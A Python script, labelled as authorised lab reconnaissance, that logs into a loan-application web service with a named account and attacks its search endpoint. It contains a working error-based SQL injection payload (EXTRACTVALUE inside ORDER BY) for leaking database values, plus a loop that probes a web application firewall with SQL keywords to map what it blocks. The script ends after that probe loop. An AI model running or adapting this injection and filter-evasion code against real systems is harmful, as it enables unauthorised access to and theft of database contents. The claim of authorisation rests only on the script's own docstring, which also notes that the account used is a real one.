#!/usr/bin/env python3
"""Authorized lab recon: WAF keyword map + schema/table enumeration via error-based SQLi.
Target: s15 FlexiCred (demo, synthetic data). Auth: sarthi.darji8 (real account, not demo)."""
import subprocess, json, urllib.parse, re, sys

IP="203.0.113.10"; H="s15.loan.flexicred.world"; JAR="/tmp/recon.jar"
USER="sarthi.darji8"; PASS="REDACTED_PASSWORD"

def curl(a,t=25): return subprocess.run(a,capture_output=True,text=True,timeout=t).stdout
def login():
    curl(["curl","-sk","-m","20","-c",JAR,"--resolve",f"{H}:443:{IP}","-H","content-type: application/json",
          "-d",json.dumps({"username":USER,"password":PASS,"admin":False}),f"https://{H}/api/auth/login"])
def raw(q):
    out=curl(["curl","-sk","-m","20","--path-as-is","--resolve",f"{H}:443:{IP}","-b",JAR,"-o","-","-w","\n%{http_code}",
              f"https://{H}/api/requests/search?q="+urllib.parse.quote(q,safe='')])
    body,_,code=out.rpartition("\n"); return code.strip(),body
def leak(expr):
    code,body=raw(f"x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,{expr})))#")
    if code=="403": return ("WAF",None)
    m=re.search(r"XPATH syntax error: '~?([^']*)'",body)
    if m: return ("LEAK",m.group(1))
    if code=="500": return ("SQL500",body[:0])
    return (code,None)

login()
print("### WAF keyword map (does the raw token reach the DB, or get 403'd?) ###")
# wrap token in a harmless context so only WAF (not SQL) decides pass/block
for tok in ["version()","@@version","database()","current_user()","user()","schema()",
            "information_schema","table_name","column_name","UNION","SELECT","FROM","WHERE",
            "GROUP_CONCAT","CONCAT_WS","SUBSTRING","MID","LIMIT","OFFSET","ORDER BY","HEX","0x7e",
            "EXTRACTVALUE","UPDATEXML","sleep","benchmark"," AND "," OR "," and "]:
    # probe via a comment so SQL stays valid-ish; classify on 403 vs not
    q="Demo'/**/"+tok.strip()+"-- -"
    code,_=raw(q)
    tag="BLOCKED(403)" if code=="403" else f"allowed({code})"
    print(f"  {tok!r:18} -> {tag}")
